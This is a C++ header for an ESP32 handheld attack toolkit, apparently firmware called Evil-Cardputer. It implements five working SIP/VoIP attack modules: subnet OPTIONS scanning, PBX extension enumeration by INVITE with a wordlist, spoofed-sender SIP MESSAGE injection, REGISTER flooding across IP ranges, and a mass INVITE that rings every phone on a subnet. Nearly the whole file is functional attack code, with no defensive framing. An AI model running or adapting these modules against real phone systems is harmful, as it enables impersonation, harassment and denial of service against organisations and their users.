#pragma once
// SIP / VoIP toolkit - faithful port of V1 sipScan / sipEnumExtensions /
// sipSpoofMessage / sipFlood / sipRingAll. Five modules over one shared SIP
// core (packet templates, branch/call-id, CIDR parser, UDP TX/RX) byte-exact
// from V1. Device-agnostic: Display/Nav/key/Storage/radio + WiFi/WiFiUDP only.
//
// WiFi: V1 assumed an already-connected STA (its "Connect to network"). V2
// modules own the radio, so each SIP module brings STA up in enter() from the
// stored config keys "wifi_ssid"/"wifi_pass" (the convention a future Connect
// module writes). No config / no link -> a faithful error screen, no crash.
#include <Arduino.h>
#include <WiFi.h>
#include <WiFiUdp.h>
#include <vector>
#include <esp_system.h>   // esp_random
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/storage.h"
#include "../../core/theme.h"   // menuTextUnfoc/menuBg for the V1 waitAndReturnToMenu result screen
#include "../../core/board.h"   // board().input: text mode so '.' in IPs is typable
#include "../../core/layout.h"  // responsive lay:: helpers (byte-identical on the Cardputer)

namespace evil {
namespace sip {

static constexpr uint16_t SIP_PORT     = 5060;
static constexpr uint16_t LOCAL_SIP_EP = 5062;

inline WiFiUDP& udp() { static WiFiUDP u; return u; }

inline String genHex(uint8_t n) {
  static const char* h = "0123456789abcdef";
  String o; o.reserve(n * 2);
  for (uint8_t i = 0; i < n; ++i) { uint8_t v = esp_random() & 0xFF; o += h[v >> 4]; o += h[v & 0x0F]; }
  return o;
}
inline String genBranch() { return "z9hG4bK-" + genHex(6); }
inline String genCallID() { return genHex(8) + "@" + WiFi.localIP().toString(); }

inline void sendSIPRaw(const IPAddress& dst, const String& pkt) {
  udp().beginPacket(dst, SIP_PORT);
  udp().write((const uint8_t*)pkt.c_str(), pkt.length());
  udp().endPacket();
}

inline String readSIPResp(unsigned long tout = 500) {
  static char buf[600];
  unsigned long st = millis();
  while (millis() - st < tout) {
    int len = udp().parsePacket();
    if (len > 0 && len < 600) {
      udp().read(buf, len); buf[len] = 0;
      char* e = strchr(buf, '\r'); if (!e) e = strchr(buf, '\n');
      if (e) *e = 0;                 // first line only (avoids String(ptr,len) ctor)
      return String(buf);
    }
    delay(10);
  }
  return "";
}

inline uint32_t ipTo32(const IPAddress& ip) {
  return ((uint32_t)ip[0] << 24) | ((uint32_t)ip[1] << 16) | ((uint32_t)ip[2] << 8) | (uint32_t)ip[3];
}
inline IPAddress ipFrom32(uint32_t v) {
  return IPAddress((v >> 24) & 0xFF, (v >> 16) & 0xFF, (v >> 8) & 0xFF, v & 0xFF);
}
// "10.0.0.0/24" or "10.0.0.7" -> network + first/last host (broadcast excluded).
inline bool parseTarget(const String& s, uint32_t& outNet, uint32_t& outFirst, uint32_t& outLast) {
  int slash = s.indexOf('/');
  IPAddress ip; uint8_t mask = 32;
  if (slash >= 0) {
    mask = s.substring(slash + 1).toInt();
    if (mask > 32) return false;
    if (!ip.fromString(s.substring(0, slash))) return false;
  } else if (!ip.fromString(s)) return false;
  uint32_t ip32 = ipTo32(ip);
  uint32_t mask32 = (mask == 0) ? 0 : (0xFFFFFFFFUL << (32 - mask));
  outNet = ip32 & mask32;
  if (mask == 32) { outFirst = outLast = ip32; }
  else { outFirst = outNet + 1; outLast = (outNet | (~mask32)) - 1; }
  return true;
}

// Bring STA up from stored creds. True if connected.
inline bool ensureSta() {
  if (WiFi.status() == WL_CONNECTED) return true;
  String ssid = storage().cfgStr("wifi_ssid");
  if (ssid.length() == 0) return false;
  String pass = storage().cfgStr("wifi_pass");
  wifiJoin(ssid.c_str(), pass.c_str());
  uint32_t t0 = millis();
  while (WiFi.status() != WL_CONNECTED && millis() - t0 < 12000) delay(100);
  return WiFi.status() == WL_CONNECTED;
}

}  // namespace sip

// ---- Shared base: prompt-sequence collection + run + result screen ----------
class SipBase : public Module {
 public:
  uint32_t caps() const override { return CAP_WIFI; }
  uint16_t heapBudgetK() const override { return 16; }

  bool enter(Context& ctx) override {
    radio().acquire(Radio::WIFI);
    staOk_ = sip::ensureSta();
    step_ = 0; inBuf_ = ""; dirty_ = true;
    if (!staOk_) { resultMsg_ = "No WiFi (set wifi_ssid)"; phase_ = RESULT; return true; }
    const char* p = promptFor(0);
    if (!p) { phase_ = startRun() ? RUN : RESULT; }
    else { prompt_ = p; inBuf_ = defaultFor(0); phase_ = COLLECT; }   // pre-fill (nav-floor accept with SELECT)
    // Text mode while collecting a field, so '.' ',' '/' (IP/URI chars) type as
    // characters instead of nav. Off in RUN/RESULT, where ';.,/' stay nav.
    board().input->setTextMode(phase_ == COLLECT);
    return true;
  }

  Tick loop(Context& ctx) override {
    Display& d = ctx.display;
    board().input->setTextMode(phase_ == COLLECT);   // follow phase: text only while collecting
    switch (phase_) {
      case RESULT:
        if (dirty_) { drawResult(d); resultStart_ = millis(); dirty_ = false; }
        if (millis() - resultStart_ >= 1500) return Tick::DONE;   // V1 waitAndReturnToMenu: fixed 1500ms auto-return, no keypress
        return Tick::CONTINUE;

      case COLLECT:
        if (ctx.nav == Nav::BACK) return Tick::DONE;              // cancel module
        if (ctx.key) {                                            // type / backspace
          if (ctx.key == '\b') { if (inBuf_.length()) inBuf_.remove(inBuf_.length() - 1); }
          else if (ctx.key >= ' ' && ctx.key < 127 && inBuf_.length() < inputCap()) inBuf_ += ctx.key;
          dirty_ = true;
        }
        if (ctx.nav == Nav::SELECT) {                             // confirm field
          if (!validateField(step_, inBuf_)) { phase_ = RESULT; dirty_ = true; return Tick::CONTINUE; }
          onField(step_, inBuf_); step_++; inBuf_ = defaultFor(step_);
          const char* p = promptFor(step_);
          if (!p) { phase_ = startRun() ? RUN : RESULT; }
          else prompt_ = p;
          dirty_ = true;
          return Tick::CONTINUE;
        }
        if (dirty_) { drawPrompt(d); dirty_ = false; }
        return Tick::CONTINUE;

      case RUN:
        if (ctx.nav == Nav::BACK) { onAbort(); return Tick::CONTINUE; }
        return runStep(ctx);
    }
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override { (void)ctx; board().input->setTextMode(false); sip::udp().stop(); radio().release(); }   // keep the STA link; arbiter decides

 protected:
  enum Phase { COLLECT, RUN, RESULT };
  Phase  phase_ = COLLECT;
  int    step_ = 0;
  String inBuf_, prompt_, resultMsg_;
  bool   dirty_ = true, staOk_ = false;
  uint32_t resultStart_ = 0;   // V1 waitAndReturnToMenu 1500ms hold start

  // Subclass contract:
  virtual const char* promptFor(int step) = 0;   // nullptr = no more inputs
  // Cat.3 (no-keyboard): a field's default pre-fill, so SELECT alone accepts it without typing
  // (e.g. the SIP Scanner pre-fills the local /24). Empty = no default. Overridable per subclass.
  virtual String      defaultFor(int step) { (void)step; return String(); }
  virtual void        onField(int step, const String& v) = 0;
  virtual bool        startRun() = 0;            // true -> RUN, false -> RESULT
  virtual Tick        runStep(Context& ctx) = 0; // incremental; call toResult() when done
  virtual void        onAbort() { toResult("aborted"); }
  // V1 promptInput had no length cap; keep inputs generous (caller name / message body).
  virtual size_t      inputCap() const { return 128; }
  // V1 validated the IP right after it was typed (sipSpoofMessage / sipEnumExtensions).
  // Return false to abort to RESULT immediately; set resultMsg_ with the reason.
  virtual bool        validateField(int step, const String& v) { (void)step; (void)v; return true; }

  void toResult(const String& m) { resultMsg_ = m; phase_ = RESULT; dirty_ = true; }

  // V1 promptInput (L25158-25164): clear, green size-1.5 prompt at (5,5), white
  // size-1.5 input echoed at (5,30). No bottom hint line.
  void drawPrompt(Display& d) {
    d.clear(color::Black);
    d.setText(color::Green, color::Black, lay::title(d)); d.text(lay::px(d, 5), lay::px(d, 5), (d.width() < 240 && (int)prompt_.length() > d.width() / 6) ? prompt_.substring(0, d.width() / 6).c_str() : prompt_.c_str());
    d.setText(color::White, color::Black, lay::title(d));
    { const char* s = inBuf_.c_str(); if (d.width() < 240) { int mx = d.width() / 6, n = (int)inBuf_.length(); if (n > mx) s += (n - mx); } d.text(lay::px(d, 5), lay::px(d, 30), s); }   // show the typing tail on narrow panels
    d.flush();
  }
  // V1 waitAndReturnToMenu (L7988-8044): clear, size 1.5, menuTextUnFocusedColor,
  // word-wrap to the screen width, center the block horizontally AND vertically.
  // No footer; the RESULT phase provides V1's fixed 1500ms hold.
  void drawResult(Display& d) {
    d.clear(theme().menuBg);
    d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d));
    std::vector<String> lines; String line, word; String m = resultMsg_ + ' ';
    for (int i = 0; i < (int)m.length(); i++) { char c = m.charAt(i);
      if (c == ' ') { String cand = line.length() ? line + " " + word : word;
        if (word.length() && d.textWidth(cand.c_str()) > d.width() && line.length()) { lines.push_back(line); line = word; }
        else line = cand; word = ""; }
      else word += c; }
    if (line.length()) lines.push_back(line);
    if (lines.empty()) lines.push_back(resultMsg_);
    int fh = d.fontHeight();
    int y = (d.height() - (int)lines.size() * fh) / 2; if (y < 0) y = 0;
    for (size_t i = 0; i < lines.size(); i++) {
      int x = (d.width() - d.textWidth(lines[i].c_str())) / 2; if (x < 0) x = 0;
      d.text(x, y + (int)i * fh, lines[i].c_str());
    }
    d.flush();
  }
};

// ============================ 1. SIP OPTIONS SCAN ============================
class SipScanModule : public SipBase {
 public:
  const char* name() const override { return "SIP Scanner"; }
 protected:
  const char* promptFor(int s) override { return s == 0 ? "IP ou CIDR > " : nullptr; }
  // Pre-fill the local /24 so a keyboard-less board scans its own subnet with SELECT alone.
  String defaultFor(int s) override {
    if (s != 0) return String();
    IPAddress ip = WiFi.localIP();
    if ((uint32_t)ip == 0) return String();
    char b[20]; snprintf(b, sizeof b, "%u.%u.%u.0/24", ip[0], ip[1], ip[2]);
    return String(b);
  }
  void onField(int, const String& v) override { tgt_ = v; }
  bool startRun() override {
    if (tgt_.isEmpty()) { resultMsg_ = "Cancelled"; return false; }
    if (!sip::parseTarget(tgt_, net_, cur_, last_)) { resultMsg_ = "Bad IP/CIDR"; return false; }
    sip::udp().begin(sip::LOCAL_SIP_EP); ok_ = ko_ = 0; drawn_ = false; return true;
  }
  Tick runStep(Context& ctx) override {
    Display& d = ctx.display;
    // V1 sipScan draws no title and never clears: the promptInput screen stays
    // on screen ("IP ou CIDR >" + typed IP) with only the OK/KO counter below.
    if (cur_ > last_) { toResult("Scan done  OK:" + String(ok_) + "  KO:" + String(ko_)); return Tick::CONTINUE; }
    IPAddress dst = sip::ipFrom32(cur_);
    String pkt = "OPTIONS sip:" + dst.toString() + " SIP/2.0\r\n"
                 "Via: SIP/2.0/UDP " + WiFi.localIP().toString() + ";branch=" + sip::genBranch() + ";rport\r\n"
                 "From: \"Evil-Cardputer\" <sip:scan@" + WiFi.localIP().toString() + ">;tag=1\r\n"
                 "To: <sip:" + dst.toString() + ">\r\n"
                 "Call-ID: " + sip::genCallID() + "\r\nCSeq: 1 OPTIONS\r\n"
                 "Max-Forwards: 70\r\nUser-Agent: Evil-Cardputer/1.4.3\r\nContent-Length: 0\r\n\r\n";
    sip::sendSIPRaw(dst, pkt);
    String resp = sip::readSIPResp();
    (resp.startsWith("SIP/2.0 200") ? ok_ : ko_)++;
    Serial.printf("[SIP-RX] %s - %s\n", dst.toString().c_str(), resp.c_str());   // V1 per-host RX log
    d.fillRect(0, lay::px(d, 100), d.width(), lay::px(d, 12), theme().menuBg);   // V1: height 12, menuBackgroundColor
    d.setText(color::White, color::Black, lay::title(d));
    char l[32]; snprintf(l, sizeof l, "OK:%u  KO:%u", ok_, ko_); d.text(lay::px(d, 5), lay::px(d, 100), l);
    d.flush();
    cur_++;
    return Tick::CONTINUE;
  }
  void onAbort() override { toResult("Scan done  OK:" + String(ok_) + "  KO:" + String(ko_)); }
  String tgt_; uint32_t net_ = 0, cur_ = 0, last_ = 0; uint16_t ok_ = 0, ko_ = 0; bool drawn_ = false;
};

// ============================ 2. ENUM (INVITE) ==============================
class SipEnumModule : public SipBase {
 public:
  const char* name() const override { return "SIP Enumeration"; }
 protected:
  const char* promptFor(int s) override {
    if (s == 0) return "PBX IP > ";
    if (s == 1) return "Mode: 1=Range  2=Wordlist > ";   // V1: two spaces before '2='
    if (mode_ == "1" && s == 2) return "Start ext > ";
    if (mode_ == "1" && s == 3) return "End ext > ";
    return nullptr;
  }
  void onField(int s, const String& v) override {
    if (s == 0) ip_ = v; else if (s == 1) mode_ = v; else if (s == 2) start_ = v.toInt(); else if (s == 3) end_ = v.toInt();
  }
  bool validateField(int s, const String& v) override {   // V1: validate PBX IP right after entry
    if (s == 0) { IPAddress t; if (!t.fromString(v)) { resultMsg_ = "Bad IP"; return false; } }
    return true;
  }
  bool startRun() override {
    IPAddress t; if (!t.fromString(ip_)) { resultMsg_ = "Bad IP"; return false; }
    pbx_ = t;
    exts_.clear();
    // Range mode: DO NOT materialize one String per extension (a 4096-cap vector
    // cost ~64KB and OOM-crashed well under the 16K budget). Iterate the numeric
    // range on the fly instead - count_ bounds the loop, ext built per tick.
    if (mode_ == "1") { count_ = (end_ >= start_) ? (size_t)(end_ - start_) + 1 : 0; }
    else if (mode_ == "2") {
      static const char* const L[] = {
        "100","101","102","199","200","201","202","299","*97","*98","*43","*60","*65","*69","#","555","700","701",
        "7000","7777","8888","9999","5900","5901","7777","9900","9999","1000","1001","1002",
        "admin","operator","reception","support","voicemail","alice","bob","guest","test","accueil", nullptr };
      for (uint8_t i = 0; L[i]; ++i) exts_.push_back(L[i]);
      count_ = exts_.size();
    } else { resultMsg_ = "Invalid mode"; return false; }
    sip::udp().begin(sip::LOCAL_SIP_EP); idx_ = 0; found_ = 0; lines_.clear(); drawn_ = false; return true;
  }
  Tick runStep(Context& ctx) override {
    Display& d = ctx.display;
    if (!drawn_) { d.clear(color::Black); d.setText(color::Green, color::Black, lay::title(d)); d.text(lay::px(d, 5), lay::px(d, 5), "Enum running…"); drawn_ = true; redrawList(d); }   // V1: UTF-8 ellipsis
    if (idx_ >= count_) { toResult("Enum done – " + String(found_) + " valid"); return Tick::CONTINUE; }   // V1: en-dash
    String ext = (mode_ == "1") ? String((unsigned)(start_ + idx_)) : exts_[idx_];
    String pkt = "INVITE sip:" + ext + "@" + ip_ + " SIP/2.0\r\n"
                 "Via: SIP/2.0/UDP " + WiFi.localIP().toString() + ";branch=" + sip::genBranch() + "\r\n"
                 "From: \"Enum\" <sip:enum@" + WiFi.localIP().toString() + ">;tag=2\r\n"
                 "To: <sip:" + ext + "@" + ip_ + ">\r\n"
                 "Call-ID: " + sip::genCallID() + "\r\nCSeq: 1 INVITE\r\n"
                 "Contact: <sip:enum@" + WiFi.localIP().toString() + ">\r\nMax-Forwards: 70\r\nContent-Length: 0\r\n\r\n";
    sip::sendSIPRaw(pbx_, pkt);
    String r = sip::readSIPResp(500);
    int nl = r.indexOf('\r'); if (nl < 0) nl = r.indexOf('\n');
    String status = nl >= 0 ? r.substring(0, nl) : r;
    if (status.startsWith("SIP/2.0 401") || status.startsWith("SIP/2.0 403") || status.startsWith("SIP/2.0 407")) {
      found_++;
      Serial.printf("[+] EXT %s exists  ->  %s\n", ext.c_str(), status.c_str());   // V1 per-hit log
      lines_.push_back("Found " + ext + " -> " + status);   // V1: full status line, incl. "SIP/2.0 "
      redrawList(d);
    }
    delay(40);   // V1: delay(40) after each sendInviteAndCheck in both modes
    idx_++;
    return Tick::CONTINUE;
  }
  void onAbort() override { toResult("Enum stopped - " + String(found_) + " valid"); }
  // V1 used M5.Display.scroll; the facade has none, so we redraw the last fit rows.
  void redrawList(Display& d) {
    const int lineH = lay::px(d, 14), yStart = lay::px(d, 16); int yMax = d.height() - lineH; int rows = (yMax - yStart) / lineH + 1;
    d.fillRect(0, yStart, d.width(), d.height() - yStart, color::Black);
    d.setText(color::White, color::Black, lay::title(d));
    int startI = (int)lines_.size() > rows ? (int)lines_.size() - rows : 0;
    int y = yStart;
    for (int i = startI; i < (int)lines_.size(); ++i) { d.text(lay::px(d, 5), y, (d.width() < 240 && (int)lines_[i].length() > d.width() / 6) ? lines_[i].substring(0, d.width() / 6).c_str() : lines_[i].c_str()); y += lineH; }
    d.flush();
  }
  IPAddress pbx_; String ip_, mode_; uint16_t start_ = 0, end_ = 0, found_ = 0; size_t idx_ = 0, count_ = 0;
  std::vector<String> exts_, lines_; bool drawn_ = false;
};

// ============================ 3. MESSAGE SPOOF ==============================
class SipSpoofModule : public SipBase {
 public:
  const char* name() const override { return "SIP Message Spoof"; }
 protected:
  const char* promptFor(int s) override {
    switch (s) { case 0: return "PBX IP > "; case 1: return "Dest ext > "; case 2: return "Caller name > "; case 3: return "Text > "; default: return nullptr; }
  }
  void onField(int s, const String& v) override { switch (s) { case 0: ip_ = v; break; case 1: dst_ = v; break; case 2: fake_ = v; break; case 3: txt_ = v; break; } }
  bool validateField(int s, const String& v) override {   // V1: validate PBX IP right after entry
    if (s == 0) { IPAddress t; if (!t.fromString(v)) { resultMsg_ = "Bad IP"; return false; } }
    return true;
  }
  bool startRun() override {
    IPAddress pbx; if (!pbx.fromString(ip_)) { resultMsg_ = "Bad IP"; return false; }
    sip::udp().begin(sip::LOCAL_SIP_EP);
    String body = txt_ + "\r\n";
    String pkt = "MESSAGE sip:" + dst_ + "@" + ip_ + " SIP/2.0\r\n"
                 "Via: SIP/2.0/UDP " + WiFi.localIP().toString() + ";branch=" + sip::genBranch() + "\r\n"
                 "From: \"" + fake_ + "\" <sip:" + fake_ + "@example.com>;tag=3\r\n"
                 "To: <sip:" + dst_ + "@" + ip_ + ">\r\n"
                 "Call-ID: " + sip::genCallID() + "\r\nCSeq: 1 MESSAGE\r\nMax-Forwards: 70\r\n"
                 "Content-Type: text/plain\r\nContent-Length: " + String(body.length()) + "\r\n\r\n" + body;
    sip::sendSIPRaw(pbx, pkt);
    String resp = sip::readSIPResp();
    resultMsg_ = (resp == "") ? "No answer" : resp;
    return false;   // one-shot -> straight to result
  }
  Tick runStep(Context&) override { return Tick::CONTINUE; }
  String ip_, dst_, fake_, txt_;
};

// ============================ 4. REGISTER FLOOD =============================
class SipFloodModule : public SipBase {
 public:
  const char* name() const override { return "SIP Flooding"; }
 protected:
  const char* promptFor(int s) override { return s == 0 ? "IP ou CIDR > " : s == 1 ? "Pkts/sec (1-50) > " : nullptr; }
  void onField(int s, const String& v) override { if (s == 0) tgt_ = v; else pps_ = constrain((int)v.toInt(), 1, 50); }
  bool startRun() override {
    if (tgt_.isEmpty()) { resultMsg_ = "Cancelled"; return false; }
    if (!sip::parseTarget(tgt_, net_, cur_, last_)) { resultMsg_ = "Bad IP/CIDR"; return false; }
    sip::udp().begin(sip::LOCAL_SIP_EP); tot_ = 0; hostUntil_ = 0; drawn_ = false; return true;
  }
  Tick runStep(Context& ctx) override {
    Display& d = ctx.display;
    if (!drawn_) { d.clear(color::Black); d.setText(color::White, color::Black, lay::title(d)); d.text(lay::px(d, 5), lay::px(d, 5), "FLOOD - ` to stop"); drawn_ = true; }
    if (cur_ > last_) { toResult("Sent " + String(tot_)); return Tick::CONTINUE; }
    IPAddress dst = sip::ipFrom32(cur_);
    if (hostUntil_ == 0) hostUntil_ = millis() + 1000;   // V1 floods each host ~1s
    String pkt = "REGISTER sip:" + dst.toString() + " SIP/2.0\r\n"
                 "Via: SIP/2.0/UDP " + WiFi.localIP().toString() + ";branch=" + sip::genBranch() + ";rport\r\n"
                 "From: <sip:flood@" + WiFi.localIP().toString() + ">;tag=F\r\n"
                 "To: <sip:flood@" + dst.toString() + ">\r\n"
                 "Call-ID: " + sip::genCallID() + "\r\nCSeq: 1 REGISTER\r\n"
                 "Contact: <sip:flood@" + WiFi.localIP().toString() + ">\r\nMax-Forwards: 70\r\nContent-Length: 0\r\n\r\n";
    uint32_t delayUS = 1000000UL / pps_;
    // one frame slice: send up to ~1/10s worth of packets, stay responsive
    int budget = pps_ / 10; if (budget < 1) budget = 1;
    for (int i = 0; i < budget && millis() < hostUntil_; ++i) { sip::sendSIPRaw(dst, pkt); tot_++; delayMicroseconds(delayUS); }
    if (millis() >= hostUntil_) { hostUntil_ = 0; cur_++; }
    d.fillRect(0, lay::px(d, 90), d.width(), lay::px(d, 12), theme().menuBg);   // V1: height 12, menuBackgroundColor
    d.setText(color::White, color::Black, lay::title(d));
    char l[40]; snprintf(l, sizeof l, "%s tot:%u", dst.toString().c_str(), tot_); l[lay::fit((int)strlen(l), d.width() / 6)] = 0; d.text(lay::px(d, 5), lay::px(d, 90), l);
    d.flush();
    return Tick::CONTINUE;
  }
  void onAbort() override { toResult("Flood aborted"); }   // V1: exactly "Flood aborted" (no count)
  String tgt_; uint32_t net_ = 0, cur_ = 0, last_ = 0, tot_ = 0, hostUntil_ = 0; uint8_t pps_ = 10; bool drawn_ = false;
};

// ============================ 5. RING ALL ===================================
class SipRingAllModule : public SipBase {
 public:
  const char* name() const override { return "SIP Ring All"; }
  uint16_t heapBudgetK() const override { return 60; }   // up to 256 dialogs (MAXH)
 protected:
  const char* promptFor(int s) override { return s == 0 ? "CIDR ex 192.168.1.0/24 > " : s == 1 ? "Ring duration s (5) > " : s == 2 ? "Add SDP ? y/N > " : nullptr; }
  void onField(int s, const String& v) override {
    if (s == 0) tgt_ = v; else if (s == 1) { ringSec_ = v.toInt(); if (ringSec_ == 0) ringSec_ = 5; } else addSDP_ = v.startsWith("y");
  }
  bool startRun() override {
    if (tgt_.isEmpty()) { resultMsg_ = "Cancelled"; return false; }
    if (!sip::parseTarget(tgt_, net_, cur_, last_)) { resultMsg_ = "Bad CIDR"; return false; }
    // I2 cap: each dialog keeps IPAddress + two heap Strings (branch ~20B, callid
    // ~32B). 1024 overran the 60K budget mid-burst (vector doubling peak alone
    // >60K). 256 fully covers a /24 (254 hosts, no truncation) and stays safe.
    const uint32_t MAXH = 256; if (last_ - cur_ + 1 > MAXH) last_ = cur_ + MAXH - 1;
    sip::udp().begin(sip::LOCAL_SIP_EP); sub_ = BURST; ci_ = 0; drawn_ = false; return true;
  }
  Tick runStep(Context& ctx) override {
    (void)ctx;   // V1 sipRingAll draws NOTHING during burst/wait/cancel: the last
                 // promptInput screen ("Add SDP ? y/N >") stays frozen until the result.
    if (sub_ == BURST) {
      if (cur_ > last_) { stopAt_ = millis() + ringSec_ * 1000UL; sub_ = WAIT; return Tick::CONTINUE; }
      IPAddress dst = sip::ipFrom32(cur_);
      String br = sip::genBranch(), cid = sip::genCallID();
      String sdp = "v=0\r\no=- 0 0 IN IP4 " + WiFi.localIP().toString() + "\r\ns=Ring\r\nc=IN IP4 " + WiFi.localIP().toString() + "\r\nt=0 0\r\nm=audio 0 RTP/AVP 0\r\n";
      String pkt = "INVITE sip:" + dst.toString() + "@" + dst.toString() + " SIP/2.0\r\n"
                   "Via: SIP/2.0/UDP " + WiFi.localIP().toString() + ";branch=" + br + ";rport\r\n"
                   "From: \"Broadcast\" <sip:ring@" + WiFi.localIP().toString() + ">;tag=R\r\n"
                   "To: <sip:" + dst.toString() + "@" + dst.toString() + ">\r\n"
                   "Call-ID: " + cid + "\r\nCSeq: 1 INVITE\r\nMax-Forwards: 70\r\n"
                   "Contact: <sip:ring@" + WiFi.localIP().toString() + ">\r\nUser-Agent: Evil-Cardputer/1.4.3\r\n" +
                   (addSDP_ ? String("Content-Type: application/sdp\r\n") : "") +
                   "Content-Length: " + String(addSDP_ ? sdp.length() : 0) + "\r\n\r\n" + (addSDP_ ? sdp : "");
      sip::sendSIPRaw(dst, pkt);
      dlg_.push_back({dst, br, cid});
      cur_++;
      return Tick::CONTINUE;
    }
    if (sub_ == WAIT) {
      if (millis() >= stopAt_) { sub_ = CANCEL; ci_ = 0; }
      return Tick::CONTINUE;
    }
    // CANCEL
    if (ci_ >= dlg_.size()) { toResult("RingAll done (" + String(dlg_.size()) + " INVITE)"); return Tick::CONTINUE; }
    CallMeta& m = dlg_[ci_];
    String c = "CANCEL sip:" + m.ip.toString() + "@" + m.ip.toString() + " SIP/2.0\r\n"
               "Via: SIP/2.0/UDP " + WiFi.localIP().toString() + ";branch=" + m.branch + ";rport\r\n"
               "From: \"Broadcast\" <sip:ring@" + WiFi.localIP().toString() + ">;tag=R\r\n"
               "To: <sip:" + m.ip.toString() + "@" + m.ip.toString() + ">\r\n"
               "Call-ID: " + m.callid + "\r\nCSeq: 1 CANCEL\r\nMax-Forwards: 70\r\nContent-Length: 0\r\n\r\n";
    sip::sendSIPRaw(m.ip, c);
    ci_++;
    return Tick::CONTINUE;
  }
  void onAbort() override {
    if (sub_ == WAIT) { sub_ = CANCEL; ci_ = 0; }           // BACK during ring -> cancel now
    else toResult("RingAll stopped (" + String(dlg_.size()) + ")");
  }
  struct CallMeta { IPAddress ip; String branch; String callid; };
  enum Sub { BURST, WAIT, CANCEL };
  String tgt_; uint32_t net_ = 0, cur_ = 0, last_ = 0, stopAt_ = 0; uint16_t ringSec_ = 5; bool addSDP_ = false, drawn_ = false;
  Sub sub_ = BURST; size_t ci_ = 0; std::vector<CallMeta> dlg_;
};

// ============================ SIP TOOLKIT (submenu) =========================
// User feedback #65-69: "rassembler les SIP dans un menu comme CCTV SIP Toolkit".
// One top-level entry that opens a submenu listing the five SIP functions by
// their exact V1 names. Selecting one REPARENTS the existing module unchanged:
// we drive its enter()/loop()/exit() lifecycle exactly as the Kernel does
// (kernel.cpp runModule), so each function keeps its behavior, screens and the
// SIP-link-keepalive byte-for-byte. The submenu itself needs no radio; each
// child acquires/releases WiFi in its own enter()/exit() as before.
class SipToolkitModule : public Module {
 public:
  const char* name() const override { return "SIP Toolkit"; }
  uint32_t    caps() const override { return CAP_WIFI; }
  // Must cover the heaviest child so the Kernel reserves enough heap before enter:
  // SIP Ring All budgets 60K (up to 256 dialogs). The others are <=16K.
  uint16_t    heapBudgetK() const override { return 60; }

  bool enter(Context& ctx) override { (void)ctx; sel_ = 0; dirty_ = true; return true; }

  Tick loop(Context& ctx) override {
    Display& d = ctx.display;
    board().input->setTextMode(false);           // submenu navigation, never text
    if (dirty_) { drawMenu(d); dirty_ = false; }
    if (ctx.nav == Nav::BACK) return Tick::DONE;  // leave the toolkit -> main menu
    if (ctx.nav == Nav::UP)   { sel_ = (sel_ + kCount - 1) % kCount; dirty_ = true; }
    if (ctx.nav == Nav::DOWN) { sel_ = (sel_ + 1) % kCount;          dirty_ = true; }
    if (ctx.nav == Nav::SELECT) { runChild(d, sel_); dirty_ = true; }
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override { (void)ctx; board().input->setTextMode(false); }

 private:
  static constexpr int kCount = 5;
  int  sel_ = 0;
  bool dirty_ = true;

  static const char* label(int i) {
    switch (i) {
      case 0: return "SIP Scanner";
      case 1: return "SIP Enumeration";
      case 2: return "SIP Message Spoof";
      case 3: return "SIP Flooding";
      default: return "SIP Ring All";
    }
  }
  static Module* make(int i) {
    switch (i) {
      case 0: return new SipScanModule();
      case 1: return new SipEnumModule();
      case 2: return new SipSpoofModule();
      case 3: return new SipFloodModule();
      default: return new SipRingAllModule();
    }
  }

  void drawMenu(Display& d) {
    d.clear(color::Black);
    d.fillRect(0, 0, d.width(), lay::px(d, 14), 0x0841);
    d.drawFastHLine(0, lay::px(d, 14), d.width(), color::Orange);
    d.setText(color::Orange, 0x0841, lay::body(d)); d.text(lay::px(d, 3), lay::px(d, 3), "SIP TOOLKIT");
    const int rowH = lay::px(d, 18), top = lay::px(d, 22);
    for (int i = 0; i < kCount; ++i) {
      int y = top + i * rowH; bool f = (i == sel_);
      if (f) d.fillRect(0, y - lay::px(d, 2), d.width(), rowH, theme().menuSelBg);
      d.setText(f ? theme().menuTextFocus : theme().menuTextUnfoc, f ? theme().menuSelBg : color::Black, lay::title(d));
      d.text(lay::px(d, 6), y, label(i));
    }
    d.flush();
  }

  // Drive a child module through the exact lifecycle the Kernel uses
  // (kernel.cpp runModule loop). Blocks until the child returns Tick::DONE,
  // then returns to this submenu. Serial 'home'/web-nav injection is omitted
  // (no SIP module overrides onSerial); BACK inside a child exits it as usual.
  void runChild(Display& d, int i) {
    Input* in = board().input;
    while (in->next() != Nav::NONE || in->nextChar()) { in->update(); }  // drain the SELECT
    Module* c = make(i);
    if (!c) return;
    Context cx{d, Nav::NONE, board().caps, 0};
    cx.fn = in->modFn(); cx.ctrl = in->modCtrl();
    d.setAutoBuffer(true);
    if (!c->enter(cx)) { delete c; return; }
    for (;;) {
      in->update();
      cx.nav  = in->next();
      cx.key  = in->nextChar();
      cx.fn   = in->modFn();
      cx.ctrl = in->modCtrl();
      if (c->loop(cx) == Tick::DONE) break;
      d.present();
      delay(5);
    }
    c->exit(cx);
    delete c;
    in->setTextMode(false);
    while (in->next() != Nav::NONE || in->nextChar()) { in->update(); }  // drain child's exit key
  }
};

}  // namespace evil
